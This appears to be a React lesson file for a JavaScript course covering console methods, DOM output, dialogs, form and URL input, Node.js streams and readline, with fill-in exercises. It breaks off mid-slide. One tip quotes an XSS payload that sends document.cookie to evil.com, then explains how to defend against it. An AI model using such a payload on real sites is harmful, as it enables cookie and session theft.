import { useState } from 'react';
import { useNavigate, Link } from 'react-router-dom';

const MAX_HEARTS = 5;

const SLIDES = [
  {
    type: 'theory',
    title: 'The Console Object - Browser and Node.js 🖥️',
    text: 'The console is one of the most important tools in JavaScript development - it is your primary window into what your program is doing at runtime.\n\nWhat the console IS:\n  The console object is a built-in global object available in:\n  • All modern browsers (Chrome, Firefox, Safari, Edge)\n  • Node.js (server-side JavaScript)\n  • Deno, Bun, and other JS runtimes\n  • Web Workers and Service Workers\n\nBrowser console:\n  • Open with: F12 → Console tab (or Ctrl+Shift+I on Windows, Cmd+Option+I on Mac)\n  • Messages appear with icons: ℹ info, ⚠ warning, ✗ error\n  • You can interact and run JS directly in the console\n  • Objects can be expanded/collapsed interactively\n  • Preserves full object references - not just snapshots\n\nNode.js console:\n  • console.log() writes to stdout\n  • console.error() writes to stderr (different stream!)\n  • Piping: node app.js > output.txt captures stdout\n  • node app.js 2> errors.txt captures stderr\n  • No browser-specific features (no CSS styling, no interactive objects)\n\nThe console object in detail:\n  typeof console          → "object"\n  console === window.console  → true (in browser)\n  // Can be destructured:\n  const { log, error, warn } = console;\n  // But careful - some methods lose their context:\n  const { table } = console;\n  table([1,2,3]);  // may throw - binds console methods to console object:\n  const log = console.log.bind(console);',
    bullets: [
      '🌐 console is a global object - available in browser, Node.js, workers, and all runtimes',
      '📤 Browser: stdout and stderr both go to DevTools; Node: they go to separate streams',
      '🔍 Browser console: objects are interactive and expandable - live references, not copies',
      '⚠️  Destructuring console methods requires .bind(console) to preserve context',
    ],
    tip: 'A subtle difference: when you console.log() an object in the browser, you see a live reference. If you log an object and then mutate it, expanding the log entry shows the MUTATED version, not the state at the time of logging. To capture a snapshot, use console.log(JSON.parse(JSON.stringify(obj))) or console.log(structuredClone(obj)) - these create a true copy at log time. This trips up many developers when debugging race conditions or async mutations.',
  },
  {
    type: 'theory',
    title: 'console.log() - Everything You Need to Know 📝',
    text: 'console.log() is the most used JavaScript function ever written. But most developers only know 20% of its capabilities.\n\nBasic usage:\n  console.log("Hello, World!");     // string\n  console.log(42);                  // number\n  console.log(true);                // boolean\n  console.log(null);                // null\n  console.log(undefined);           // undefined\n\nMultiple arguments - separated by a space:\n  console.log("Name:", "Alice", "Age:", 30);\n  // Output: Name: Alice Age: 30\n  console.log(1, 2, 3, [4, 5]);      // 1 2 3 [4, 5]\n  console.log({x: 1}, {y: 2});       // {x: 1} {y: 2}\n\nLogging objects and arrays:\n  const user = { name: "Alice", role: "admin", id: 1 };\n  console.log(user);           // [browser: expandable object]\n  console.log("User:", user);  // User: {name: "Alice", role: "admin", id: 1}\n\n  const arr = [1, 2, 3, [4, 5]];\n  console.log(arr);            // [1, 2, 3, Array(2)] - expandable\n  console.log(...arr);         // 1 2 3 [4, 5] - spread flattens\n\nReturn value:\n  console.log() always returns undefined.\n  const result = console.log("hi");  // prints "hi"\n  console.log(result);               // undefined\n\nCommon patterns:\n  // Labeled logging:\n  console.log("items:", items.length, items);\n  // Quick variable inspection:\n  console.log({ score, level, lives });  // {score: 10, level: 3, lives: 5}\n  // Array shorthand - show name and value:\n  const x = 42; console.log({ x }); // { x: 42 }',
    bullets: [
      '📤 Multiple args: console.log(a, b, c) - printed with spaces between them',
      '🏷️  Label trick: console.log({ myVar }) - prints "{ myVar: value }" using shorthand',
      '📦 Objects are live references in browser - expand to see current state',
      '🔄 console.log(...arr) spreads the array - each element is a separate argument',
    ],
    tip: 'The { variableName } shorthand is extremely useful for debugging. Instead of console.log("score:", score, "level:", level) - which is verbose and easy to mis-type - write console.log({ score, level }). The object shorthand { score } is equivalent to { score: score }, so you get output like { score: 10, level: 3 }. The variable name appears automatically as the key, preventing the common bug of logging the wrong label. This is the #1 console.log debugging trick professionals use.',
  },
  {
    type: 'theory',
    title: 'printf-Style Formatting and CSS Styling in the Console 🎨',
    text: 'console.log() supports printf-style substitution strings and even CSS styling in the browser - features most developers never use.\n\nSubstitution specifiers:\n  %s  - string substitution\n  %d  - integer substitution (truncates floats)\n  %i  - integer substitution (same as %d)\n  %f  - float substitution\n  %o  - object (optimal formatting with expandable tree)\n  %O  - object (generic object formatting)\n  %c  - CSS style (applies to following text)\n\n  console.log("Name: %s, Age: %d", "Alice", 30.9);\n  // "Name: Alice, Age: 30"\n\n  console.log("Value: %f", 3.14159);\n  // "Value: 3.14159"\n\n  console.log("User object: %o", { name: "Alice", id: 1 });\n  // Shows expandable object in browser\n\nCSS styling with %c:\n  console.log(\n      "%cSuccess! %cUser created",\n      "color: green; font-weight: bold; font-size: 16px;",\n      "color: #333; font-size: 14px;"\n  );\n  // "Success!" appears in green bold, "User created" in dark gray\n\n  // Common styled patterns:\n  console.log(\n      "%c INFO ",\n      "background: #2196F3; color: white; padding: 2px 4px; border-radius: 3px;",\n      "Loading user data..."\n  );\n\n  // Library brand header:\n  console.log(\n      "%c MyLib v1.0.0 ",\n      "background: linear-gradient(135deg, #667eea, #764ba2); color: white; padding: 4px 8px; border-radius: 4px; font-weight: bold;"\n  );\n\nLimitation: CSS styling only works in browser DevTools, not in Node.js console.',
    bullets: [
      '🔤 %s, %d, %f: printf-style - console.log("Hello %s", name)',
      '🎨 %c: apply CSS to text - background, color, font, padding all work',
      '📋 Multiple %c: each one applies to the text following it until the next %c',
      '⚠️  CSS styling is browser-only - Node.js ignores %c and prints the style string',
    ],
    tip: 'Many popular libraries (React, Vue, Angular, Redux) print a styled banner in the console when they initialize - using %c with brand colors. You\'ve seen "Download the React DevTools" in green text - that\'s %c. For development tools or internal libraries, adding a styled console greeting helps developers know which version is running. Use it sparingly in application code - excessive styling makes logs harder to read in production monitoring tools.',
  },
  {
    type: 'theory',
    title: 'All Console Methods - Complete Reference 📚',
    text: 'The console object has 20+ methods. Here is every one you need to know.\n\nLogging levels:\n  console.log("normal info")      // default, no icon\n  console.info("informational")   // ℹ icon, same as log in most browsers\n  console.warn("warning!")        // ⚠ yellow background, stack trace in some\n  console.error("error!")         // ✗ red background, includes stack trace\n  console.debug("debug info")     // hidden by default in browser (filter needed)\n\nObject inspection:\n  console.dir(element)            // shows DOM element as JS object (not HTML)\n  console.dirxml(element)         // shows DOM element as HTML tree\n  console.log(element)            // shows as HTML in browser\n\nTabular display:\n  console.table(data)             // displays array/object as a table\n\nGrouping:\n  console.group("Group Name")     // start collapsed group\n  console.groupCollapsed("Name")  // start EXPANDED group\n  console.groupEnd()              // end group\n\nTiming:\n  console.time("label")           // start timer\n  console.timeLog("label")        // log elapsed time without stopping\n  console.timeEnd("label")        // stop timer and log total elapsed\n\nCounting:\n  console.count("label")          // increment and log count for label\n  console.countReset("label")     // reset count for label to 0\n\nStack trace:\n  console.trace("label")          // print stack trace from current call\n\nAssertion:\n  console.assert(condition, msg)  // only logs if condition is FALSE\n\nClear:\n  console.clear()                 // clear console output\n\nMemory (Chrome-specific):\n  console.memory                  // heap memory usage info',
    bullets: [
      '🔴 console.error(): red + stack trace - use for actual errors, not just important info',
      '⏱️  console.time("label") + console.timeEnd("label"): measure code execution time',
      '🔢 console.count("label"): auto-increments each call - great for loop debugging',
      '❗ console.assert(false, "msg"): only outputs when condition is false - like a soft assert',
    ],
    tip: 'Use the right log level for the right message. console.log for general debugging, console.info for important lifecycle events, console.warn for degraded-but-working situations (e.g., deprecated API used, falling back to slower path), console.error for actual errors. In production logging infrastructure (Datadog, Splunk, CloudWatch), log levels are filtered and aggregated - if you use console.log for everything, you lose the ability to filter just errors or warnings. Many production setups strip console.log but keep console.error.',
  },
  {
    type: 'theory',
    title: 'console.table() - Visualizing Data Structures 📊',
    text: 'console.table() is one of the most underused console methods - it displays arrays and objects as a formatted table in the browser DevTools.\n\nWith an array of objects:\n  const users = [\n      { id: 1, name: "Alice", role: "admin",  active: true  },\n      { id: 2, name: "Bob",   role: "user",   active: true  },\n      { id: 3, name: "Carol", role: "user",   active: false },\n  ];\n  console.table(users);\n  // Displays:\n  // ┌─────────┬────┬───────┬─────────┬────────┐\n  // │ (index) │ id │ name  │ role    │ active │\n  // ├─────────┼────┼───────┼─────────┼────────┤\n  // │    0    │  1 │ Alice │ admin   │ true   │\n  // │    1    │  2 │ Bob   │ user    │ true   │\n  // │    2    │  3 │ Carol │ user    │ false  │\n  // └─────────┴────┴───────┴─────────┴────────┘\n\nFilter columns - second argument:\n  console.table(users, ["name", "role"]);\n  // Shows only name and role columns\n\nWith a plain array:\n  console.table([10, 20, 30, 40]);\n  // Shows (index) and Values columns\n\nWith a plain object:\n  console.table({ width: 1920, height: 1080, dpi: 96 });\n  // Shows key and value columns\n\nIn Node.js:\n  console.table() works in Node.js 10+ - renders ASCII table to stdout\n  // Same output format but ASCII art borders\n\nWhen to use console.table:\n  • Debugging arrays of API response objects\n  • Comparing object states side by side\n  • Verifying data transformations\n  • Reviewing configuration objects',
    bullets: [
      '📊 console.table(arr): renders as a table with column headers from object keys',
      '🎯 Second argument: console.table(data, ["col1", "col2"]) - filter columns shown',
      '🖥️  Works in Node.js 10+ - renders ASCII table to stdout',
      '✅ Perfect for debugging API responses, data transformations, config objects',
    ],
    tip: 'console.table() is sortable in Chrome DevTools - click any column header to sort by that column ascending, click again for descending. This makes it extremely useful for quickly finding the min/max of a field, checking for duplicates, or spotting outliers in a dataset. When you\'re debugging why a list renders in the wrong order, console.table() your data and sort by the field you\'re ordering by - you\'ll immediately see if the data is wrong or the rendering logic is wrong.',
  },
  {
    type: 'theory',
    title: 'console.group(), console.time(), and console.count() ⏱️',
    text: 'Three console methods that supercharge debugging of complex flows, performance, and repeated operations.\n\nconsole.group() - organize logs hierarchically:\n  console.group("User Authentication");\n    console.log("Checking credentials...");\n    console.log("Username:", username);\n    console.group("Token validation");\n      console.log("Token:", token.slice(0,20) + "...");\n      console.log("Expiry:", new Date(token.exp * 1000));\n    console.groupEnd();\n    console.log("Auth result: success");\n  console.groupEnd();\n  // Browser shows collapsible grouped sections\n  // groupCollapsed() starts the group COLLAPSED (user must click to expand)\n\nconsole.time() - measure execution:\n  console.time("sort 100k items");\n  const sorted = largeArray.sort((a, b) => a - b);\n  console.timeEnd("sort 100k items");\n  // → "sort 100k items: 23.456ms"\n\n  // Log intermediate times without stopping:\n  console.time("process");\n  // ... step 1 ...\n  console.timeLog("process");    // → "process: 5.2ms"\n  // ... step 2 ...\n  console.timeLog("process");    // → "process: 12.8ms"\n  console.timeEnd("process");    // → "process: 18.4ms"\n\n  // Multiple simultaneous timers:\n  console.time("fetch");\n  console.time("render");\n  // The timer labels are independent\n\nconsole.count() - track how many times code runs:\n  for (const item of items) {\n      console.count("processed items");\n      // → "processed items: 1"\n      // → "processed items: 2"\n      // ... etc.\n  }\n  console.countReset("processed items");  // reset to 0\n\n  // Without label - uses "default":\n  function myFn() {\n      console.count();  // "default: 1", "default: 2"...\n  }',
    bullets: [
      '📁 group()/groupEnd(): hierarchical logs - collapsible in browser DevTools',
      '⏱️  time("label")/timeEnd("label"): millisecond-precision execution timer',
      '📊 timeLog("label"): snapshot elapsed time without stopping the timer',
      '🔢 count("label"): auto-increments - shows how many times a code path is hit',
    ],
    tip: 'console.time() uses the performance API internally (performance.now()) which has sub-millisecond precision. For microbenchmarking, prefer performance.now() directly: const start = performance.now(); // ... code; const duration = performance.now() - start; This gives you a number you can record and compare programmatically. For quick "is this slow?" checks, console.time() is perfect. For rigorous benchmarking, use a dedicated tool like Benchmark.js - the JIT compiler and garbage collector can skew simple timing measurements significantly.',
  },
  {
    type: 'fillblank',
    title: 'Your Turn! ✏️',
    instruction: 'To log a message ONLY when a condition is FALSE - like a soft assertion - use console.__________("message"). If the condition is true, nothing is printed.',
    codeParts: ['// console.assert() - only outputs when condition is FALSE:\nconst age = 25;\n\n// These assertions PASS (condition is true) - nothing printed:\nconsole.', '(age >= 0, "Age cannot be negative");\nconsole.', '(typeof age === "number", "Age must be a number");\n\n// This assertion FAILS (condition is false) - prints error:\nconsole.', '(age < 18, "Expected minor but got adult");\n// → "Assertion failed: Expected minor but got adult"\n// Includes stack trace in most environments'],
    answer: 'assert',
    tiles: ['assert', 'check', 'verify', 'test'],
  },
  {
    type: 'theory',
    title: 'Output to the Browser DOM - innerHTML, textContent, createElement 🌐',
    text: 'The console is for developers. For users, output goes to the DOM - the webpage itself.\n\ndocument.write() - the ancient method (AVOID):\n  document.write("<h1>Hello</h1>");\n  // Works only before the page finishes loading.\n  // Called after load: WIPES the entire document! ← catastrophic\n  // Never use in modern code.\n\ntextContent - safe text output:\n  const el = document.getElementById("output");\n  el.textContent = "Hello, World!";    // raw text, no HTML parsed\n  el.textContent = "<b>Bold?</b>";     // displays literally - no bold\n  // Completely XSS-safe: never interprets content as HTML\n  // Reading: el.textContent includes hidden elements\n\ninnerHTML - rich HTML output (use carefully):\n  el.innerHTML = "<strong>Hello</strong> World";\n  el.innerHTML = `<ul>${items.map(i => `<li>${i}</li>`).join("")}</ul>`;\n  // Parses HTML and creates real DOM elements\n  // ⚠️  NEVER insert user input directly:\n  el.innerHTML = userInput;  // XSS attack if userInput contains <script>!\n  // Always sanitize: use DOMPurify library or escape manually\n\ninnerText - visible text only:\n  el.innerText = "Hello";  // like textContent but respects CSS visibility\n  // el.innerText reading excludes hidden elements\n  // Triggers layout reflow - slower than textContent\n\nCreating elements programmatically:\n  const para = document.createElement("p");\n  para.textContent = "Dynamically created paragraph";\n  para.className = "highlight";\n  para.style.color = "blue";\n  document.body.appendChild(para);\n\n  // Template string + innerHTML for structures:\n  const div = document.createElement("div");\n  div.innerHTML = `\n      <h2>${escapeHtml(title)}</h2>\n      <p>${escapeHtml(body)}</p>\n  `;\n  document.body.appendChild(div);',
    bullets: [
      '🚫 document.write(): never use - wipes the document if called after load',
      '✅ textContent: safe text output - never interprets HTML, XSS-proof',
      '⚠️  innerHTML: powerful but dangerous - NEVER insert unsanitized user input',
      '🏗️  createElement + appendChild: the cleanest way to build DOM structure',
    ],
    tip: 'The XSS (Cross-Site Scripting) vulnerability via innerHTML is one of the most common web security bugs. If you set el.innerHTML = userInput and a user enters <script>fetch("https://evil.com?c="+document.cookie)</script>, the browser executes that script, stealing cookies. Mitigation: (1) Use textContent instead of innerHTML for text-only content. (2) Use DOMPurify to sanitize HTML before inserting. (3) Use Content Security Policy headers to block inline scripts. Rule of thumb: if it came from the user, use textContent.',
  },
  {
    type: 'theory',
    title: 'innerHTML vs textContent vs innerText - The Differences 🔍',
    text: 'These three properties all deal with element content but behave very differently. Knowing when to use each prevents bugs and security vulnerabilities.\n\ntextContent - raw text, no HTML:\n  Reading:\n    const el with HTML: <b>Hello</b> World\n    el.textContent  → "Hello World"  (strips all tags)\n    // Includes text inside HIDDEN elements (<script>, <style>, hidden divs)\n\n  Writing:\n    el.textContent = "<b>Bold</b>";  → displays literally as "<b>Bold</b>"\n    // No HTML parsing - safest for user-generated content\n    // Fastest - no HTML parsing needed\n\ninnerText - visible text only:\n  Reading:\n    Respects CSS (hidden elements excluded)\n    Respects line breaks and white-space CSS\n    el.innerText   → "Hello World"  (same for visible content)\n    // TRIGGERS LAYOUT (reflow) - avoid in loops or performance-critical paths\n\n  Writing:\n    Same as textContent for writing\n    // Slightly slower than textContent\n\ninnerHTML - full HTML content:\n  Reading:\n    el with: <b>Hello</b> World\n    el.innerHTML → "<b>Hello</b> World"  (preserves HTML)\n\n  Writing:\n    el.innerHTML = "<b>Bold</b>";  → renders bold text\n    // Parses HTML and creates DOM elements\n    // Destroys and recreates all child elements - event listeners lost!\n    // Triggers full DOM parse + reflow\n    // ⚠️  XSS risk with user content\n\nPractical decision tree:\n  User-generated content      → textContent (always)\n  Simple text display         → textContent\n  Building HTML structures    → createElement + appendChild (safest)\n  Building HTML from trusted  → innerHTML with sanitization\n  Reading visible text only   → innerText\n  Reading all text incl. hidden → textContent',
    bullets: [
      '✅ textContent: fastest, safest - use for all plain text output',
      '👁️  innerText: respects CSS visibility - triggers layout reflow on read',
      '🔴 innerHTML: parses HTML - destroys child event listeners on write; XSS risk',
      '🏗️  createElement: safest for structure - keeps event listeners, no XSS',
    ],
    tip: 'A common bug: el.innerHTML = newHTML destroys all event listeners attached to child elements, because innerHTML tears down and rebuilds the DOM nodes. If you have button.addEventListener("click", handler) and then reset the parent\'s innerHTML, the button gets replaced with a new element - the listener is gone. Fix: use more targeted DOM updates (update specific text nodes with textContent), use event delegation (listen on a parent), or use a framework like React which handles this for you.',
  },
  {
    type: 'theory',
    title: 'Browser Input - alert(), prompt(), and confirm() 💬',
    text: 'The browser provides three built-in dialog functions for basic user interaction. They are simple but have serious limitations.\n\nalert() - display a message:\n  alert("Hello, World!");\n  alert(`Error: ${errorMessage}`);\n  // Returns: undefined\n  // Shows an "OK" button\n  // BLOCKS JavaScript execution until dismissed\n  // BLOCKS the UI thread - page freezes\n  // Cannot be styled or customized\n  // Some browsers suppress it in certain contexts (iframes, repeated calls)\n\nprompt() - ask for text input:\n  const name = prompt("What is your name?");\n  // Returns: the string entered, OR null if cancelled\n  // Important: always returns a STRING (not number, boolean, etc.)\n\n  const age = prompt("Enter your age:");\n  console.log(typeof age);   // "string" even if user typed "25"\n  const ageNum = Number(age); // must convert manually\n\n  // Handling cancellation:\n  const input = prompt("Enter value:");\n  if (input === null) {\n      console.log("User cancelled");\n  } else if (input.trim() === "") {\n      console.log("Empty input");\n  } else {\n      console.log("Got:", input);\n  }\n\n  // Second argument: default value:\n  const city = prompt("Enter your city:", "New York");\n\nconfirm() - ask yes/no question:\n  const ok = confirm("Are you sure you want to delete?");\n  // Returns: true (OK clicked) or false (Cancel clicked)\n  if (ok) { deleteRecord(); }\n\nWhy NOT to use these in production:\n  • They BLOCK the entire JavaScript thread - no other code runs\n  • They cannot be styled to match your UI\n  • Mobile browsers often suppress or heavily modify them\n  • They feel jarring and outdated\n  • Modern alternative: custom modal dialogs or <dialog> element',
    bullets: [
      '🛑 alert/prompt/confirm: BLOCK the JS thread - no async, no UI updates while open',
      '📝 prompt() always returns a STRING - convert with Number(), parseInt(), etc.',
      '⚠️  prompt() returns null if user clicks Cancel - always check for null!',
      '✅ Modern alternative: <dialog> element or custom modal components',
    ],
    tip: 'The HTML <dialog> element is the modern replacement for all three legacy dialog functions. It\'s a native browser element: const dlg = document.createElement("dialog"); dlg.innerHTML = "<p>Confirm?</p><button>OK</button>"; document.body.appendChild(dlg); dlg.showModal(). It can be styled with CSS, supports backdrop, is accessible (focus trapping, Escape key), and returns a result via dlg.returnValue. It\'s supported in all modern browsers. For React/Vue, use a modal component library like Headless UI or Radix UI for accessibility-complete dialog implementations.',
  },
  {
    type: 'fillblank',
    title: 'Your Turn! ✏️',
    instruction: 'The prompt() function always returns a __________ - even if the user types a number. If the user clicks Cancel it returns null. Always check the return value before using it.',
    codeParts: ['// prompt() returns a STRING (or null for Cancel):\nconst input = prompt("Enter your age:");\n\n// WRONG - comparing string to number:\nif (input > 17) { console.log("Adult"); }  // "18" > 17 → true (coercion) - FRAGILE\n\n// CORRECT - check for null first, then convert:\nif (input === null) {\n    console.log("Cancelled");\n} else {\n    const age = Number(input);\n    if (isNaN(age)) {\n        console.log("Invalid number");\n    } else if (age >= 18) {\n        console.log("Adult");\n    }\n}\n\n// typeof the return value:\nconsole.log(typeof prompt("Enter something:")); // "', '" or "object" (null)'],
    answer: 'string',
    tiles: ['string', 'number', 'boolean', 'object'],
  },
  {
    type: 'theory',
    title: 'DOM Input - Reading from Form Elements 🎛️',
    text: 'Real applications read user input from HTML form elements, not from prompt(). Here is how to work with every type.\n\nText input and textarea:\n  const nameInput = document.getElementById("name");\n  const value = nameInput.value;          // current text - always a string\n  nameInput.value = "Pre-filled text";    // set programmatically\n  nameInput.focus();                      // focus the input\n  nameInput.select();                     // select all text\n\nListening for input:\n  // "input" event - fires on EVERY keystroke:\n  nameInput.addEventListener("input", (e) => {\n      console.log("Live value:", e.target.value);\n  });\n  // "change" event - fires when value COMMITS (blur or Enter):\n  nameInput.addEventListener("change", (e) => {\n      console.log("Committed:", e.target.value);\n  });\n  // "keydown" - fires before input, can preventDefault:\n  nameInput.addEventListener("keydown", (e) => {\n      if (e.key === "Enter") { submitForm(); }\n      if (e.key === "Escape") { nameInput.value = ""; }\n  });\n\nCheckbox:\n  const checkbox = document.getElementById("agree");\n  const checked = checkbox.checked;    // boolean: true or false\n  const value = checkbox.value;        // the "value" attribute (often "on")\n\nRadio buttons:\n  const radios = document.querySelectorAll("input[name=color]");\n  const selected = [...radios].find(r => r.checked)?.value;  // "red", "blue", etc.\n\nSelect dropdown:\n  const select = document.getElementById("country");\n  select.value;                        // selected option value\n  select.selectedIndex;                // index of selected option\n  select.options[select.selectedIndex].text;  // display text of selected\n\nFile input:\n  const fileInput = document.getElementById("file");\n  const file = fileInput.files[0];     // File object\n  const name = file.name;\n  const size = file.size;\n  const reader = new FileReader();\n  reader.onload = (e) => console.log(e.target.result);  // file content\n  reader.readAsText(file);',
    bullets: [
      '📝 input.value: always a string - convert with Number(), parseFloat() etc.',
      '⌨️  "input" event: fires every keystroke; "change" fires on commit - choose wisely',
      '☑️  checkbox.checked: boolean - not checkbox.value (which is the HTML attribute)',
      '📁 FileReader: read file contents as text, ArrayBuffer, or Data URL',
    ],
    tip: 'For form validation, the "input" event is better than "change" for instant feedback (highlight errors as the user types). But for expensive operations like API calls, "change" or debounced "input" is better - you don\'t want to send an API request on every keystroke. Debouncing: let timer; input.addEventListener("input", () => { clearTimeout(timer); timer = setTimeout(() => apiCall(input.value), 300); }); This waits 300ms after the user stops typing before calling the API.',
  },
  {
    type: 'theory',
    title: 'Reading URL Parameters and Query Strings 🔗',
    text: 'URLs are a form of input - query string parameters, path parameters, and hash fragments all carry information your JavaScript can read.\n\nURLSearchParams - reading query strings:\n  // For URL: https://example.com/search?q=javascript&page=2&sort=date\n  const params = new URLSearchParams(window.location.search);\n\n  params.get("q")           → "javascript"\n  params.get("page")        → "2"          // always a string!\n  params.get("missing")     → null\n  params.has("sort")        → true\n  params.has("filter")      → false\n\n  // Convert page to number:\n  const page = Number(params.get("page")) || 1;\n\n  // Multiple values for same key:\n  // URL: ?color=red&color=blue\n  params.getAll("color")    → ["red", "blue"]\n\n  // Iterate all params:\n  for (const [key, value] of params) {\n      console.log(key, "=", value);\n  }\n\n  // Convert to plain object:\n  const obj = Object.fromEntries(params);\n\nBuilding query strings:\n  const params = new URLSearchParams();\n  params.set("q", "JavaScript tutorial");\n  params.set("page", "1");\n  params.append("tag", "beginner");\n  params.append("tag", "free");\n  params.toString()  → "q=JavaScript+tutorial&page=1&tag=beginner&tag=free"\n  // Automatically URL-encodes special characters!\n\nwindow.location - full URL breakdown:\n  window.location.href      // full URL: "https://example.com/path?q=hi#section"\n  window.location.origin    // "https://example.com"\n  window.location.pathname  // "/path"\n  window.location.search    // "?q=hi"\n  window.location.hash      // "#section"\n  window.location.hostname  // "example.com"\n  window.location.protocol  // "https:"',
    bullets: [
      '🔗 URLSearchParams: the standard API for reading and building query strings',
      '📝 params.get(): always returns a STRING or null - convert to number explicitly',
      '🔢 params.getAll("key"): use when same key appears multiple times',
      '🔒 URLSearchParams auto-encodes special characters - safer than string concatenation',
    ],
    tip: 'Never build query strings with string concatenation: url + "?q=" + userInput. If userInput contains &, =, ?, or # characters, the URL breaks or exposes security issues. Always use URLSearchParams: const params = new URLSearchParams({ q: userInput }); const url = "/search?" + params.toString(). URLSearchParams automatically encodes special characters: spaces become + or %20, & becomes %26, preventing injection bugs. The URL class combines both: const url = new URL("/search", location.origin); url.searchParams.set("q", input); url.href gives the complete safe URL.',
  },
  {
    type: 'theory',
    title: 'Node.js Console - stdout, stderr, and process 🟢',
    text: 'In Node.js, output goes to system streams rather than browser DevTools. Understanding the distinction is critical for production applications.\n\nconsole.log vs process.stdout.write:\n  console.log("Hello");          // writes "Hello\\n" to stdout (adds newline)\n  process.stdout.write("Hello"); // writes "Hello" to stdout (NO newline)\n  process.stdout.write("Hello\\n"); // same as console.log\n\n  // Practical difference:\n  process.stdout.write("Loading ");\n  for (let i = 0; i < 5; i++) {\n      process.stdout.write(".");\n  }\n  process.stdout.write("\\n");\n  // Output: "Loading ....." (all on one line)\n\nconsole.error goes to stderr:\n  console.error("Something went wrong");  // → stderr stream\n  process.stderr.write("error details\\n"); // → stderr stream\n\n  // Why it matters:\n  node app.js > output.txt        // stdout only - errors still show in terminal\n  node app.js > output.txt 2>&1   // both stdout and stderr to file\n  node app.js 2> errors.txt       // stderr only to file\n\nChecking if running in TTY (interactive terminal):\n  process.stdout.isTTY   // true if connected to terminal, false if piped\n  // Use to decide: color output only if in terminal:\n  const useColors = process.stdout.isTTY;\n\nprocess.exit() - end the program:\n  process.exit(0);    // exit successfully\n  process.exit(1);    // exit with error code\n  // By convention: 0 = success, non-zero = error\n  // Exit codes are read by shell scripts and CI/CD systems\n\nconsole in Node vs browser:\n  console.log({obj}) // Node: [Object: null prototype] {obj: ...} format\n                     // Browser: expandable interactive object\n  console.log(Symbol()) // Node: Symbol(), Browser: Symbol()',
    bullets: [
      '📤 console.log() → stdout; console.error() → stderr - different streams!',
      '🔤 process.stdout.write(): no automatic newline - for progress bars/overwriting',
      '🔢 process.exit(0): success; process.exit(1): error - shell scripts read this',
      '🖥️  process.stdout.isTTY: detect if running in a terminal or piped to a file',
    ],
    tip: 'The stdout vs stderr separation is essential for Unix composability. When you run node generate.js | less, you pipe stdout to a pager - only output that belongs to the user (the generated content) goes through the pipe. Error messages and debug logs go to stderr and appear directly in the terminal, not in the pipe. If console.error() wrote to stdout, your pipe would mix error messages with the actual program output, breaking the downstream consumer. This is why always use console.error() for diagnostics, never console.log().',
  },
  {
    type: 'theory',
    title: 'Node.js Input - Reading from stdin with readline 📖',
    text: 'Node.js programs often need to read input from the terminal or from piped data. The readline module is the standard way to do this.\n\nBasic readline setup:\n  import readline from "readline";\n  // or: const readline = require("readline");\n\n  const rl = readline.createInterface({\n      input: process.stdin,\n      output: process.stdout,\n  });\n\n  // Ask a single question:\n  rl.question("What is your name? ", (answer) => {\n      console.log(`Hello, ${answer}!`);\n      rl.close();  // MUST close - otherwise Node.js keeps waiting\n  });\n\nReading line by line:\n  const rl = readline.createInterface({ input: process.stdin });\n\n  rl.on("line", (line) => {\n      console.log("Received:", line);\n  });\n  rl.on("close", () => {\n      console.log("Input stream ended");\n      process.exit(0);\n  });\n  // Use: echo "hello" | node app.js\n  // Or:  node app.js < input.txt\n\nPromise-based reading (modern Node.js 17+):\n  import readline from "readline/promises";\n  const rl = readline.createInterface({\n      input: process.stdin,\n      output: process.stdout,\n  });\n  const name = await rl.question("Name: ");     // awaitable!\n  const age  = await rl.question("Age: ");\n  rl.close();\n  console.log(`${name} is ${Number(age)} years old`);\n\nAll lines as array:\n  const lines = [];\n  for await (const line of rl) {\n      lines.push(line);\n  }\n  // After loop: lines contains all input lines',
    bullets: [
      '📖 readline.createInterface({ input: process.stdin }): standard Node.js input',
      '❓ rl.question("prompt", callback): ask and receive one answer',
      '⚡ readline/promises (Node 17+): await rl.question() - cleaner async style',
      '🔄 for await (const line of rl): iterate all lines asynchronously - modern and clean',
    ],
    tip: 'Always call rl.close() after you\'re done reading, or your Node.js program will hang waiting for more input. The event loop stays alive as long as there are open stdin streams. A common beginner bug: the program finishes all its logic but never exits because readline is still listening. If you forget rl.close(), just add a timeout: setTimeout(() => process.exit(0), 0) - though fixing the root cause (closing readline) is better. The readline/promises module with async/await makes forgetting rl.close() less likely because the control flow is linear.',
  },
  {
    type: 'fillblank',
    title: 'Your Turn! ✏️',
    instruction: 'In Node.js, after calling readline.createInterface(), you must call rl.__________ () when finished reading - otherwise the program stays running indefinitely waiting for more input.',
    codeParts: ['import readline from "readline";\n\nconst rl = readline.createInterface({\n    input: process.stdin,\n    output: process.stdout,\n});\n\nrl.question("Enter your name: ", (name) => {\n    console.log(`Hello, ${name}!`);\n    rl.', '();   // REQUIRED - releases stdin, allows program to exit\n});\n\n// Modern promise-based version (Node 17+):\nimport readline from "readline/promises";\nconst rl2 = readline.createInterface({ input: process.stdin, output: process.stdout });\nconst answer = await rl2.question("Name: ");\nrl2.', '();   // still required even with promises!'],
    answer: 'close',
    tiles: ['close', 'end', 'stop', 'exit'],
  },
  {
    type: 'theory',
    title: 'Environment Variables - process.env 🌍',
    text: 'Environment variables are a fundamental way programs receive configuration from their environment - secrets, connection strings, feature flags, and runtime settings.\n\nReading environment variables:\n  process.env.NODE_ENV          // "development", "production", "test"\n  process.env.PORT              // "3000" (always a string!)\n  process.env.DATABASE_URL      // "postgresql://..."\n  process.env.API_KEY           // "sk-..."\n  process.env.NONEXISTENT       // undefined - not null\n\n  // Always convert types:\n  const port = Number(process.env.PORT) || 3000;\n  const isDebug = process.env.DEBUG === "true";  // string "true", not boolean\n  const maxRetries = parseInt(process.env.MAX_RETRIES ?? "3", 10);\n\nSetting env vars when running:\n  # Unix/Mac:\n  PORT=8080 NODE_ENV=production node server.js\n  # Windows PowerShell:\n  $env:PORT=8080; node server.js\n  # Windows cmd:\n  set PORT=8080 && node server.js\n\n.env files with dotenv:\n  // Install: npm install dotenv\n  // .env file (NEVER commit to git):\n  PORT=3000\n  DATABASE_URL=postgresql://localhost/mydb\n  JWT_SECRET=my-super-secret-key\n  DEBUG=false\n\n  // Load at app start:\n  import "dotenv/config";  // ESM - loads .env automatically\n  // or: require("dotenv").config();\n\n  // After loading:\n  process.env.PORT        → "3000"\n  process.env.JWT_SECRET  → "my-super-secret-key"\n\nCommon pattern for required variables:\n  function requireEnv(name) {\n      const value = process.env[name];\n      if (!value) throw new Error(`Missing required env var: ${name}`);\n      return value;\n  }\n  const dbUrl = requireEnv("DATABASE_URL");',
    bullets: [
      '🔑 process.env.VAR_NAME: always returns a STRING or undefined - never null',
      '🔒 Never hardcode secrets - use .env files (and add .env to .gitignore!)',
